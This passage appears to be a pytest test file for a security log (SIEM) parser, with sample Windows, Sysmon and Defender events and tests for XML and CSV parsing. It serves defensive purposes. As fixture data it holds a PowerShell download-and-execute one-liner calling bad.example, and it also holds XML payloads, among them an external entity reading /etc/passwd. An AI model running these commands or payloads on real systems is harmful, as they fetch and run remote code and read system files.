            "EventID": 4624,
            "Channel": "Security",
            "ProviderName": "Microsoft-Windows-Security-Auditing",
            "Computer": "DC01",
            "TimeCreated": "2026-12-25T10:15:00Z",
            "EventData": {
                "TargetUserName": "alice",
                "TargetDomainName": "CORP",
                "LogonType": "10",
                "IpAddress": "203.0.113.5",
            },
        },
        {"action": "logon", "outcome": "success", "user": "alice", "src_ip": "203.0.113.5"},
    ),
    "w4624sys": (
        {
            "EventID": 4624,
            "Channel": "Security",
            "ProviderName": "Microsoft-Windows-Security-Auditing",
            "Computer": "DC01",
            "TimeCreated": "2026-12-25T10:15:00Z",
            "EventData": {"TargetUserName": "DC01$", "LogonType": "3", "IpAddress": "-"},
        },
        {"action": "other", "user": "dc01$"},
    ),
    "w4740": (
        {
            "EventID": 4740,
            "Channel": "Security",
            "ProviderName": "Microsoft-Windows-Security-Auditing",
            "Computer": "DC01",
            "TimeCreated": "2026-12-25T10:15:00Z",
            "EventData": {
                "TargetUserName": "alice",
                "TargetDomainName": "WS-1",
                "SubjectUserName": "DC01$",
            },
        },
        {"action": "account_locked", "target_user": "alice"},
    ),
    "w4732": (
        {
            "EventID": 4732,
            "Channel": "Security",
            "ProviderName": "Microsoft-Windows-Security-Auditing",
            "Computer": "DC01",
            "TimeCreated": "2026-12-25T10:15:00Z",
            "EventData": {
                "TargetUserName": "Administrators",
                "TargetSid": "S-1-5-32-544",
                "MemberSid": "S-1-5-21-9",
                "MemberName": "-",
                "SubjectUserName": "admin",
            },
        },
        {"action": "group_member_added", "severity": "high"},
    ),
    "w4771": (
        {
            "EventID": 4771,
            "Channel": "Security",
            "ProviderName": "Microsoft-Windows-Security-Auditing",
            "Computer": "DC01",
            "TimeCreated": "2026-12-25T10:15:00Z",
            "EventData": {
                "TargetUserName": "alice",
                "IpAddress": "::ffff:10.0.5.20",
                "Status": "0x18",
            },
        },
        {"action": "logon", "outcome": "failure", "src_ip": "10.0.5.20"},
    ),
    "w7045": (
        {
            "EventID": 7045,
            "Channel": "System",
            "ProviderName": "Service Control Manager",
            "Computer": "DC01",
            "TimeCreated": "2026-12-25T10:15:00Z",
            "EventData": {
                "ServiceName": "evil",
                "ImagePath": "C:\\x.exe",
                "AccountName": "LocalSystem",
            },
        },
        {"action": "service_installed", "command_line": "C:\\x.exe"},
    ),
    "w4104": (
        {
            "EventID": 4104,
            "Channel": "Microsoft-Windows-PowerShell/Operational",
            "ProviderName": "Microsoft-Windows-PowerShell",
            "Computer": "DC01",
            "TimeCreated": "2026-12-25T10:15:00Z",
            "EventData": {
                "ScriptBlockText": "IEX (New-Object Net.WebClient).DownloadString('http://bad.example/a')"
            },
        },
        {"action": "process_start", "process": "powershell.exe"},
    ),
    "w1116": (
        {
            "EventID": 1116,
            "Channel": "Microsoft-Windows-Windows Defender/Operational",
            "ProviderName": "Microsoft-Windows-Windows Defender",
            "Computer": "DC01",
            "TimeCreated": "2026-12-25T10:15:00Z",
            "EventData": {
                "Threat Name": "Trojan:Win32/X",
                "Path": "file:_C:\\x.exe",
                "Severity Name": "Severe",
            },
        },
        {
            "action": "threat_detected",
            "rule_name": "Trojan:Win32/X",
            "severity": "high",
            "file_path": "C:\\x.exe",
        },
    ),
    "sys1": (
        {
            "EventID": 1,
            "Channel": "Microsoft-Windows-Sysmon/Operational",
            "ProviderName": "Microsoft-Windows-Sysmon",
            "Computer": "DC01",
            "TimeCreated": "2026-12-25T10:15:00Z",
            "EventData": {
                "Image": "C:\\Windows\\cmd.exe",
                "CommandLine": "cmd /c whoami",
                "ParentImage": "C:\\w.exe",
                "User": "CORP\\alice",
                "Hashes": "MD5=44D88612FEA8A8F36DE82E1278ABB02F,SHA256=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA",
            },
        },
        {
            "action": "process_start",
            "process": "cmd.exe",
            "user": "alice",
            "file_hash": "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
        },
    ),
    "sys3": (
        {
            "EventID": 3,
            "Channel": "Microsoft-Windows-Sysmon/Operational",
            "ProviderName": "Microsoft-Windows-Sysmon",
            "Computer": "DC01",
            "TimeCreated": "2026-12-25T10:15:00Z",
            "EventData": {
                "Image": "C:\\Windows\\cmd.exe",
                "User": "CORP\\alice",
                "SourceIp": "10.0.5.20",
                "SourcePort": "5000",
                "DestinationIp": "198.51.100.23",
                "DestinationPort": "443",
                "Protocol": "tcp",
                "DestinationHostname": "bad.example",
            },
        },
        {"action": "connection_allowed", "dst_ip": "198.51.100.23", "domain": "bad.example"},
    ),
    "sys22": (
        {
            "EventID": 22,
            "Channel": "Microsoft-Windows-Sysmon/Operational",
            "ProviderName": "Microsoft-Windows-Sysmon",
            "Computer": "DC01",
            "TimeCreated": "2026-12-25T10:15:00Z",
            "EventData": {
                "Image": "C:\\Windows\\cmd.exe",
                "QueryName": "bad.example",
                "User": "CORP\\alice",
            },
        },
        {"action": "dns_query", "domain": "bad.example"},
    ),
}


@pytest.mark.parametrize("name", RECORDS)
def test_cloud_and_windows_records(name: str) -> None:
    record, expected = RECORDS[name]
    row = parse(record)
    assert {k: row[k] for k in expected} == expected
    assert row["timestamp"] == datetime(2026, 12, 25, 10, 15, tzinfo=UTC)


# --- XML and CSV ---

WINDOWS_XML = (
    "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System>"
    "<Provider Name='Microsoft-Windows-Security-Auditing' Guid='{5}'/><EventID>4625</EventID>"
    "<TimeCreated SystemTime='2026-12-25T10:15:01.1234567Z'/><Channel>Security</Channel>"
    "<Computer>DC01.corp.example</Computer></System><EventData>"
    "<Data Name='TargetUserName'>alice</Data><Data Name='LogonType'>3</Data>"
    "<Data Name='IpAddress'>10.0.5.20</Data></EventData></Event>"
)


def test_windows_events_as_xml() -> None:
    row = parse(WINDOWS_XML)
    got = {k: row[k] for k in ("source_type", "action", "outcome", "user", "src_ip", "host")}
    assert got == {"source_type": "windows", "action": "logon", "outcome": "failure", "user": "alice",
                   "src_ip": "10.0.5.20", "host": "dc01.corp.example"}  # fmt: skip
    assert row["raw"] == WINDOWS_XML
    assert str(row["timestamp"]).startswith("2026-12-25 10:15:01")
    body = f"<Events>\n{WINDOWS_XML}\n{WINDOWS_XML.replace('alice', 'bob')}\n</Events>"
    assert [("bob" in str(r)) for r in split_body(body.encode())] == [False, True]


def test_other_xml_is_read_like_json() -> None:
    row = parse('<log level="info"><action>logon</action><outcome>failure</outcome>'
                "<user>carol</user><src_ip>203.0.113.9</src_ip></log>")  # fmt: skip
    assert (row["user"], row["src_ip"], row["action"]) == ("carol", "203.0.113.9", "logon")


@pytest.mark.parametrize("text", [
    '<!DOCTYPE x [<!ENTITY a "aaaa">]><x>&a;</x>', '<?xml version="1.0"?><!DOCTYPE x SYSTEM "file:///etc/passwd"><x/>',
    "<a>" * 3000 + "</a>" * 3000, "<x>" + "<y/>" * 5000 + "</x>", "<x><y></x>", "<x>" + "z" * 600_000 + "</x>",
])  # fmt: skip
def test_dangerous_xml_is_not_opened(text: str) -> None:
    from app.siem.xml_records import load_xml

    assert load_xml(text) is None


def test_custom_csv_format() -> None:
    definition = CustomParserDefinition(
        format="csv", pattern="when;who;address;result", fields={"user": "who", "src_ip": "address"},
        constants={"action": "logon", "category": "authentication"}, timestamp_field="when",
    )  # fmt: skip
    parser = CustomParser("door", definition)
    env = Envelope(received_at=NOW)
    event = parser.parse('2026-12-25T10:00:00Z;"smith; j";10.0.0.9;ok', None, env)
    assert event
    assert (event["user"], event["src_ip"], event["fields"]) == (
        "smith; j",
        "10.0.0.9",
        {"result": "ok"},
    )
    assert parser.parse("when;who;address;result", None, env) is None
    with pytest.raises(ValueError, match="name the columns"):
        CustomParserDefinition(format="csv", pattern="one")
